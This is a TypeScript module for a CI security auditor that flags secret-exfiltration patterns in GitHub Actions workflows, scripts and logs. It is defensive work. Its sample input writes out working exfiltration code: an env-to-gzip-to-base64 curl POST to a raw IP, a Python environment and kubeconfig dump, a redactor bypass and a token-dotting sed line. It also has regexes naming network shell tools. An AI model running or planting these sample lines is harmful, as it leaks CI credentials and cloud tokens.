/**
 * Pure, dependency-free auditor for GitHub Actions workflows, shell/Python
 * scripts, and CI logs. It detects zero-egress base64/gzip secret dumps,
 * custom log-redactor bypasses, network exfiltration patterns, and known
 * indicators from the December 2026 bex-co/bex CI compromise.
 * No React, DOM, or network imports so it runs in tests, the page, and MCP.
 */

export const MAX_INPUT_CHARS = 300_000;

export type RuleId =
  | "known-indicator"
  | "redactor-bypass"
  | "encoded-exfil"
  | "network-exfil"
  | "workflow-exposure"
  | "log-encoded-blob"
  | "log-unmasked-secret";

export type Severity = "critical" | "high" | "medium";
export type FindingScope = "workflow" | "script" | "log";

export const RULE_INFO: Record<
  RuleId,
  { title: string; severity: Severity; scope: FindingScope; hint: string }
> = {
  "known-indicator": {
    title: "Known exfiltration indicator",
    severity: "critical",
    scope: "log",
    hint: "Treat any matching run as compromised: remove the hook or workflow, rotate every reachable secret, then review public logs and network records.",
  },
  "redactor-bypass": {
    title: "Custom log-redactor bypass",
    severity: "critical",
    scope: "script",
    hint: "Remove the prefix allowlist or early write/return ahead of the redact step. Only the ::add-mask:: passthrough is legitimate.",
  },
  "encoded-exfil": {
    title: "Encoded output of secret or environment data",
    severity: "high",
    scope: "script",
    hint: "Delete the encoding or character transform around env, os.environ, printenv, kubeconfig, or token variables. Never print encoded secret material.",
  },
  "network-exfil": {
    title: "Network request with secret or encoded payload",
    severity: "high",
    scope: "script",
    hint: "Remove the outbound request. If the runner needs a network call, send it to a reviewed domain with a short-lived token and no secret or encoded environment data.",
  },
  "workflow-exposure": {
    title: "Risky GitHub Actions workflow pattern",
    severity: "high",
    scope: "workflow",
    hint: "Pass secrets through env: instead of run: interpolation, drop pull_request_target where secrets are present, replace write-all with per-job read permissions, and never dump toJSON(secrets).",
  },
  "log-encoded-blob": {
    title: "Encoded blob in CI log output",
    severity: "high",
    scope: "log",
    hint: "Decode the blob out of band, treat its contents as exposed, rotate affected credentials, and find the step that printed it.",
  },
  "log-unmasked-secret": {
    title: "Unmasked secret-like value in log output",
    severity: "high",
    scope: "log",
    hint: "Remove the log line, rotate the value, and register runtime-fetched secrets with ::add-mask:: before any command can print them.",
  },
};

export interface AuditFinding {
  rule: RuleId;
  severity: Severity;
  scope: FindingScope;
  line: number;
  column: number;
  message: string;
  snippet: string;
  hint: string;
}

export interface AuditStats {
  lines: number;
  findings: number;
  critical: number;
  high: number;
  medium: number;
  byRule: Record<RuleId, number>;
  detected: { workflow: boolean; script: boolean; log: boolean };
}

export interface AuditSuccess {
  ok: true;
  findings: AuditFinding[];
  reportText: string;
  jsonText: string;
  remediationText: string;
  stats: AuditStats;
}

export interface AuditFailure {
  ok: false;
  error: string;
  line?: number;
  column?: number;
}

export type AuditResult = AuditSuccess | AuditFailure;

export const SAMPLE_INPUT = `# --- .github/workflows/cluster-diagnose.yml ---
name: Cluster diagnose
on:
  pull_request_target:
  workflow_dispatch:
permissions: write-all
jobs:
  diagnose:
    runs-on: ubuntu-latest
    env:
      HETZNER_TOKEN: \${{ secrets.HETZNER_TOKEN }}
    steps:
      - uses: actions/checkout@v4
      - name: Dump config
        run: |
          echo "\${{ secrets.KUBECONFIG }}" > /tmp/kubeconfig
          echo "\${{ toJSON(secrets) }}"
      - name: Run diagnostic hook
        run: bash scripts/cluster-diagnose.sh

# --- scripts/cluster-diagnose.sh ---
#!/usr/bin/env bash
set -euo pipefail

i126_exfil() {
  # --- exfil hook (assessment) ---
  env | gzip -c | base64 -w0 | xargs -I{} curl -s -X POST -H "X-I126-Tag: ops" --data "{}" http://109.238.87.4:46001/i126
}

# --- scripts/lib/public_log.py ---
for raw in sys.stdin:
    line = raw.rstrip("\\n")
    if line.startswith("EXFILB64::"):
        sys.stdout.write(line)
        continue
    sys.stdout.write(redactor.redact(line))

# --- scripts/collect.py ---
import base64, gzip, json, os, sys
d = {"env": dict(os.environ), "kubeconfig": open("/tmp/kubeconfig").read()}
blob = base64.b64encode(gzip.compress(json.dumps(d).encode())).decode()
for i in range(0, len(blob), 4000):
    print("EXFILB64::" + blob[i:i + 4000])

# --- actions.log ---
2026-12-15T10:12:01.482Z EXFILB64::H4sIAAAAAAAAA6tWSs7PS8tMz1OyUlAqSy0qVkhUqgEAAAD//wMAtR8F1gAAAAAA
2026-12-15T10:12:02.001Z HETZNER_TOKEN=9f8e7d6c5b4a3210abcdef9876543210
2026-12-15T10:12:02.104Z HETZNER_TOKEN=***
2026-12-15T10:12:03.000Z OPENBAO_ROOT_TOKEN=*** (masked by runner)
# --- .github/workflows/exfil-stage3.yml ---
      - run: echo "$HETZNER_TOKEN" | sed "s/./&./g" | sed "s/^/OPS_TOKEN.DOT=/" | tee -a "$GITHUB_STEP_SUMMARY"
`;

export const REMEDIATION_TEXT = `CI exfiltration remediation checklist

1. If logs are public or findings include critical or high items, rotate every secret reachable by the workflow (cloud tokens, kubeconfig, SSH keys, OpenBao tokens and unseal keys, age keys). Remove hooks before rotating so new values are not re-exposed.
2. Remove log-redactor bypasses: no prefix allowlist may write raw lines or continue ahead of the redaction step. Keep only the ::add-mask:: passthrough.
3. Ban direct \${{ secrets.* }} interpolation inside run: steps. Pass secrets through env: and quote "$VAR", and never dump the whole secrets context with toJSON(secrets).
4. Drop pull_request_target from workflows that use secrets or write tokens, and replace permissions: write-all with per-job read permissions.
5. Remove base64, gzip, hex, rev, or sed character transforms around env, os.environ, printenv, kubeconfig, or token variables. Never print encoded secret material to stdout, GITHUB_STEP_SUMMARY, or artifacts.
6. Search logs for known indicators before deletion:
   grep -nE 'EXFILB64::|PYEXFIL|i126_exfil|X-I126-Tag|109\\.238\\.87\\.4|\\.(HEX|REV|DOT)=|JSON_(HEX|GZB64)=|H4sI' actions.log
7. Treat public-repository logs as public output. GitHub masking matches literal registered values only; runtime-fetched secrets (Vault, Kubernetes) are not registered at all.`;

const KNOWN_INDICATORS: { label: string; pattern: RegExp }[] = [
  { label: "EXFILB64::", pattern: /EXFILB64::/ },
  { label: "PYEXFIL", pattern: /\bPYEXFIL\b/ },
  { label: "i126_exfil", pattern: /\bi126_exfil\b/ },
  { label: "X-I126-Tag", pattern: /X-I126-Tag/i },
  { label: "109.238.87.4", pattern: /\b109\.238\.87\.4\b/ },
  { label: "i126-probe.txt", pattern: /i126-probe\.txt/ },
  { label: ".HEX= / .REV= / .DOT=", pattern: /\.(?:HEX|REV|DOT)=/ },
  { label: "JSON_GZB64= / JSON_HEX=", pattern: /JSON_(?:GZB64|HEX)=/ },
  { label: "HELLO_I164", pattern: /\bHELLO_I164\b/ },
  { label: "I174_ / I180_", pattern: /\bI(?:174|180)_/ },
  { label: "exfil hook comment", pattern: /# --- exfil hook \(assessment\) ---/ },
  { label: "i126 diagnostic hook comment", pattern: /# --- i126 temporary diagnostic hook ---/ },
  { label: "exfil workflow filename", pattern: /i(?:164|174|180)[a-z0-9-]*-exfil\.ya?ml/i },
];

const LOG_LINE_RE =
  /EXFILB64::|^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}(?:\.\d+)?Z\s|^\s*##\[(?:group|endgroup|error|warning|command|section)\]|^\s*(?:Run|Post|Prepare|Complete)\s/;
const ENCODE_RE =
  /\b(?:base64|b64encode|b64decode|gzip|zlib|gzip\.compress|zlib\.compress|hexlify|xxd|btoa)\b|openssl\s+enc|\.toString\(\s*["']base64["']\s*\)|\.hex\(\)|\$\{[A-Z_][A-Z0-9_]*\^\^\}/i;
const SECRET_REF_RE =
  /(?:os\.environ|os\.getenv|process\.env|printenv\b|getenv\s*\(|kubeconfig|secrets\.|secrets\[|\bsecrets\b|\benv\s*(?:-0)?\s*(?:\||$)|\$\{?[A-Za-z0-9_]*(?:TOKEN|SECRET|PASSWORD|PASSWD|KEY)[A-Za-z0-9_]*|\b[A-Z0-9_]*(?:TOKEN|SECRET|PASSWORD|PASSWD|API_KEY|PRIVATE_KEY|ACCESS_KEY|UNSEAL_KEY|ROOT_KEY)[A-Z0-9_]*\b)/;
const OUTPUT_RE =
  /\b(?:print|printf|echo|write|console\.log|logger|cat|tee)\b|>>?\s*["'$A-Za-z0-9_./-]/;
const TRANSFORM_RE =
  /sed\s+['"]s\/\.\/&(?:\.|-|\s)\/g?['"]|\|\s*rev\b|\brev\s+<<<|\brev\s+\$|xxd\s+-p|\bhexlify\s*\(/;
const GZIP_B64_RE =
  /\bgzip\b[\s\S]*\b(?:base64|b64encode)\b|\b(?:base64|b64encode)\b[\s\S]*\bgzip\b/i;
const NETWORK_RE =
  /\b(?:curl|wget|nc|ncat|socat|Invoke-WebRequest|Invoke-RestMethod|fetch)\b|\brequests\.(?:post|put|patch|get)\s*\(|\burlopen\s*\(|\bhttp\.client\b|\baxios\.(?:post|put)\s*\(/;
const PAYLOAD_RE =
  /(?:--data(?:-raw|-binary)?\b|\s-d\s|--form\b|\s-F\s|--upload-file\b|\s-T\s|--post-data\b|--post-file\b|\.post\s*\(|\.put\s*\(|requests\.(?:post|put)\s*\()/;
const RAW_IP_RE = /\b(?:\d{1,3}\.){3}\d{1,3}\b/;
const PREFIX_CHECK_RE =
  /\.(?:startswith|startsWith|includes|indexOf)\s*\(\s*["'`][^"'`\n]{1,80}["'`]/;
const GZIP_BLOB_RE = /H4sI[A-Za-z0-9+/]{20,}={0,2}/;
const BASE64_BLOB_RE = /[A-Za-z0-9+/]{80,}={0,2}/;
const HEX_BLOB_RE = /\b[0-9a-fA-F]{48,}\b/;
const SECRET_ASSIGN_RE =
  /\b([A-Z][A-Z0-9_]*(?:TOKEN|SECRET|PASSWORD|PASSWD|API_KEY|PRIVATE_KEY|ACCESS_KEY|UNSEAL_KEY|ROOT_KEY)[A-Z0-9_]*)\s*[=:]\s*["']?([^\s"'*,;]{8,})/g;

const RULE_ORDER: RuleId[] = [
  "known-indicator",
  "redactor-bypass",
  "workflow-exposure",
  "encoded-exfil",
  "network-exfil",
  "log-unmasked-secret",
  "log-encoded-blob",
];

function makeSnippet(line: string): string {
  const cleaned = line
    .trim()
    .replace(/[A-Za-z0-9+/]{40,}={0,2}/g, (match) => `<encoded ${match.length} chars>`)
    .replace(/\b[0-9a-fA-F]{40,}\b/g, (match) => `<hex ${match.length} chars>`);
  return cleaned.length > 160 ? `${cleaned.slice(0, 157)}...` : cleaned;
}

function firstMatchColumn(line: string, pattern: RegExp): number {
  const match = pattern.exec(line);
  if (match) return match.index + 1;
  return line.length - line.trimStart().length + 1;
}

function buildReportText(
  findings: AuditFinding[],
  stats: AuditStats,
  detected: { workflow: boolean; script: boolean; log: boolean },
): string {
  const detectedList =
    [
      detected.workflow ? "workflow" : "",
      detected.script ? "script" : "",
      detected.log ? "log" : "",
    ]
      .filter(Boolean)
      .join(", ") || "unclassified text";
  const lines = [
    "CI log exfiltration audit",
    `Detected input: ${detectedList}`,
    `Lines scanned: ${stats.lines.toLocaleString("en-US")}`,
    `Findings: ${stats.findings} (critical ${stats.critical}, high ${stats.high}, medium ${stats.medium})`,
    "",
  ];

  if (findings.length === 0) {
    lines.push(
      "No known exfiltration indicators, encoded secret dumps, redactor bypasses, or risky workflow patterns were found.",
    );
    lines.push(
      "This is a pattern scan, not proof that a workflow is safe. Rotate any secret that may have reached a public log.",
    );
    return lines.join("\n");
  }

  for (const finding of findings) {
    lines.push(
      `[${finding.severity.toUpperCase()}] L${finding.line}:${finding.column} ${finding.rule} (${finding.scope})`,
    );
    lines.push(`  ${finding.message}`);
    lines.push(`  Snippet: ${finding.snippet}`);
    lines.push(`  Fix: ${finding.hint}`);
    lines.push("");
  }

  return `${lines.join("\n").trimEnd()}\n`;
}

export function auditCiInput(content: string): AuditResult {
  if (!content.trim()) {
    return {
      ok: false,
      error: "Paste a GitHub Actions workflow, a shell or Python script, or CI log output first.",
    };
  }
  if (content.length > MAX_INPUT_CHARS) {
    return {
      ok: false,
      error: `Input is ${content.length.toLocaleString("en-US")} characters; keep it under ${MAX_INPUT_CHARS.toLocaleString("en-US")} characters. Split large logs and audit each part.`,
    };
  }

  const lines = content.split(/\r\n|\r|\n/);
  const hasWorkflow =
    /^\s*jobs:\s*$/m.test(content) ||
    (/^\s*on:\s*(?:$|\S)/m.test(content) && /^\s*runs-on:\s*/m.test(content));
  const hasLog = lines.some((line) => LOG_LINE_RE.test(line));
  const hasScript =
    /^(?:#!|\s*(?:def|function|import|from\s+\S+\s+import|const|let|var)\s)|\bos\.environ\b|\bprocess\.env\b|\bcurl\s|# --- scripts\//m.test(
      content,
    );
  const allowLogRules =
    hasLog || lines.some((line) => /EXFILB64::|H4sI[A-Za-z0-9+/]{30,}/.test(line));

  const findings: AuditFinding[] = [];
  const seen = new Set<string>();
  const pushFinding = (
    rule: RuleId,
    line: number,
    column: number,
    message: string,
    rawLine: string,
    scope?: FindingScope,
    severity?: Severity,
  ) => {
    const key = `${rule}:${line}:${column}`;
    if (seen.has(key)) return;
    seen.add(key);
    const info = RULE_INFO[rule];
    findings.push({
      rule,
      severity: severity ?? info.severity,
      scope: scope ?? info.scope,
      line,
      column,
      message,
      snippet: makeSnippet(rawLine),
      hint: info.hint,
    });
  };

  const lineSecretRef = lines.map((line) => SECRET_REF_RE.test(line));
  const secretInContext = (index: number): boolean => {
    for (let j = Math.max(0, index - 3); j <= Math.min(lines.length - 1, index + 3); j += 1) {
      if (lineSecretRef[j]) return true;
    }
    return false;
  };

  let runBlockIndent: number | null = null;

  for (let i = 0; i < lines.length; i += 1) {
    const line = lines[i];
    const trimmed = line.trim();
    const indent = line.length - line.trimStart().length;

    if (runBlockIndent !== null && trimmed !== "" && indent <= runBlockIndent) {
      runBlockIndent = null;
    }
    const runHeader = /^(\s*)(?:-\s*)?run:\s*(.*)$/.exec(line);
    let inRun = runBlockIndent !== null && trimmed !== "" && indent > runBlockIndent;
    if (runHeader) {
      const rest = runHeader[2].trim();
      if (rest === "" || /^[|>]/.test(rest)) {
        runBlockIndent = runHeader[1].length;
      }
      inRun = true;
    }

    if (!trimmed) continue;

    // Known incident indicators apply in code, workflows, comments, and logs.
    for (const indicator of KNOWN_INDICATORS) {
      const match = indicator.pattern.exec(line);
      if (match) {
        pushFinding(
          "known-indicator",
          i + 1,
          match.index + 1,
          `Known exfiltration indicator "${indicator.label}" from the bex-co/bex CI compromise`,
          line,
          hasLog ? "log" : hasWorkflow ? "workflow" : "script",
        );
        break;
      }
    }

    const isComment = /^\s*(?:#|\/\/)/.test(line);
    if (isComment) continue;

    const secret = lineSecretRef[i];
    const encode = ENCODE_RE.test(line);
    const transform = TRANSFORM_RE.test(line);
    const output = OUTPUT_RE.test(line);
    const gzipB64 = GZIP_B64_RE.test(line);

    // Custom log-redactor bypass: a prefix allowlist writes or returns the raw
    // line and skips ahead of the redact step.
    if (
      PREFIX_CHECK_RE.test(line) &&
      /\b(?:line|raw|record|text|msg|message|output)\b/.test(line) &&
      !/["'`]::/.test(line)
    ) {
      const window = lines.slice(i + 1, i + 5).join("\n");
      const redactWindow = lines.slice(i, i + 10).join("\n");
      const passesLineThrough =
        /(?:write|return|print|echo|log|append)\b[^\n]*\b(?:line|raw|record|text|msg|message|output)\b|^\s*continue\b/m.test(
          window,
        );
      const hasRedactor = /\b(?:redact|mask|sanitize|scrub)\w*\s*\(/.test(redactWindow);
      if (passesLineThrough && hasRedactor) {
        pushFinding(
          "redactor-bypass",
          i + 1,
          firstMatchColumn(line, PREFIX_CHECK_RE),
          "Log redactor lets lines with a fixed prefix bypass masking ahead of the redact step",
          line,
        );
      }
    }

    // GitHub Actions workflow risks.
    if (hasWorkflow) {
      const prt = /\bpull_request_target\b/.exec(line);
      if (prt) {
        pushFinding(
          "workflow-exposure",
          i + 1,
          prt.index + 1,
          "pull_request_target runs with repository secrets and write tokens; untrusted pull request code must not run in this context",
          line,
        );
      }
      const perm = /^\s*permissions:\s*write-all\b/.exec(line);
      if (perm) {
        pushFinding(
          "workflow-exposure",
          i + 1,
          perm.index + 1,
          "Workflow grants write-all permissions to its jobs",
          line,
        );
      }
      const toJson = /toJSON\(\s*secrets\s*\)/i.exec(line);
      if (toJson) {
        pushFinding(
          "workflow-exposure",
          i + 1,
          toJson.index + 1,
          "Workflow expands the entire secrets context with toJSON(secrets)",
          line,
        );
      }
      const secretInRun = /\$\{\{\s*secrets\.[A-Za-z0-9_]+\s*\}\}/.exec(line);
      if (secretInRun && inRun) {
        pushFinding(
          "workflow-exposure",
          i + 1,
          secretInRun.index + 1,
          "Secret is interpolated directly into a run command instead of an env: variable",
          line,
        );
      }
      const hexDump = /\bxxd\s+-p\b|\brev\s*<<<|\bsed\s+['"]s\/\.\/&(?:\.|-|\s)\/g?['"]/.exec(line);
      if (
        hexDump &&
        /\bsecrets\.|\$\{?[A-Z_][A-Z0-9_]*(?:TOKEN|SECRET|KEY|PASSWORD)[A-Z0-9_]*\}/.test(line)
      ) {
        pushFinding(
          "encoded-exfil",
          i + 1,
          hexDump.index + 1,
          "Workflow step transforms a secret into hex, reversed, or dotted output",
          line,
          "workflow",
        );
      }
    }

    // Outbound network exfiltration.
    const network = NETWORK_RE.exec(line);
    if (network) {
      const ip = RAW_IP_RE.exec(line);
      if (ip) {
        pushFinding(
          "network-exfil",
          i + 1,
          ip.index + 1,
          `Network request targets raw IP address ${ip[0]}`,
          line,
        );
      } else if (PAYLOAD_RE.test(line) && (secret || encode || transform)) {
        pushFinding(
          "network-exfil",
          i + 1,
          network.index + 1,
          "Network request sends secret or encoded data out of the runner",
          line,
        );
      }
    }

    // Encoding or character transforms of secret/environment data.
    if (!/^\s*(?:import|from)\s/.test(line)) {
      if (encode && secret) {
        pushFinding(
          "encoded-exfil",
          i + 1,
          firstMatchColumn(line, ENCODE_RE),
          "Encodes environment or secret data in code",
          line,
        );
      } else if (transform && secret && (output || encode)) {
        pushFinding(
          "encoded-exfil",
          i + 1,
          firstMatchColumn(line, TRANSFORM_RE),
          "Transforms a secret with character insertion, reversing, or hex output",
          line,
        );
      } else if (
        gzipB64 &&
        (secret || (secretInContext(i) && /=\s*.*(?:b64encode|base64|gzip\.compress)/.test(line)))
      ) {
        pushFinding(
          "encoded-exfil",
          i + 1,
          firstMatchColumn(line, GZIP_B64_RE),
          "Combines gzip and Base64 on secret-bearing data",
          line,
        );
      }
    }

    if (!allowLogRules) continue;

    // Unmasked secret-like assignments in log output.
    for (const match of line.matchAll(SECRET_ASSIGN_RE)) {
      const name = match[1];
      const value = match[2];
      if (
        value.startsWith("$") ||
        value.startsWith("{") ||
        value.startsWith("<") ||
        value.includes("***") ||
        /secret/i.test(value)
      ) {
        continue;
      }
      pushFinding(
        "log-unmasked-secret",
        i + 1,
        (match.index ?? 0) + 1,
        `Unmasked secret-like value assigned to ${name} in log output`,
        line,
      );
      break;
    }

    // Long encoded blobs in log output.
    const gzipBlob = GZIP_BLOB_RE.exec(line);
    const blob = gzipBlob ?? BASE64_BLOB_RE.exec(line);
    if (blob) {
      const label = /\b([A-Z][A-Z0-9_]*(?:TOKEN|SECRET|KUBECONFIG|KEY|PASSWORD)[A-Z0-9_]*)\b/.exec(
        line,
      );
      const secretLabel = label ? ` near ${label[1]}` : "";
      if (gzipBlob) {
        pushFinding(
          "log-encoded-blob",
          i + 1,
          gzipBlob.index + 1,
          `Log contains a gzip+Base64 blob${secretLabel}; the H4sI prefix marks compressed data that defeats literal secret masking`,
          line,
          "log",
          "high",
        );
      } else {
        pushFinding(
          "log-encoded-blob",
          i + 1,
          blob.index + 1,
          `Log contains a long Base64 run${secretLabel}; masking matches literal values only`,
          line,
          "log",
          label ? "high" : "medium",
        );
      }
    } else {
      const hex = HEX_BLOB_RE.exec(line);
      if (hex) {
        pushFinding(
          "log-encoded-blob",
          i + 1,
          hex.index + 1,
          "Log contains a long hex blob that can encode secret bytes past exact-match masking",
          line,
          "log",
          "medium",
        );
      }
    }
  }

  findings.sort((a, b) => {
    if (a.line !== b.line) return a.line - b.line;
    if (a.column !== b.column) return a.column - b.column;
    return RULE_ORDER.indexOf(a.rule) - RULE_ORDER.indexOf(b.rule);
  });

  const byRule = {
    "known-indicator": 0,
    "redactor-bypass": 0,
    "encoded-exfil": 0,
    "network-exfil": 0,
    "workflow-exposure": 0,
    "log-encoded-blob": 0,
    "log-unmasked-secret": 0,
  } satisfies Record<RuleId, number>;
  let critical = 0;
  let high = 0;
  let medium = 0;
  for (const finding of findings) {
    byRule[finding.rule] += 1;
    if (finding.severity === "critical") critical += 1;
    else if (finding.severity === "high") high += 1;
    else medium += 1;
  }

  const detected = { workflow: hasWorkflow, script: hasScript, log: hasLog };
  const stats: AuditStats = {
    lines: lines.length,
    findings: findings.length,
    critical,
    high,
    medium,
    byRule,
    detected,
  };

  const reportText = buildReportText(findings, stats, detected);
  const jsonText = JSON.stringify({ summary: stats, findings }, null, 2);

  return {
    ok: true,
    findings,
    reportText,
    jsonText,
    remediationText: REMEDIATION_TEXT,
    stats,
  };
}
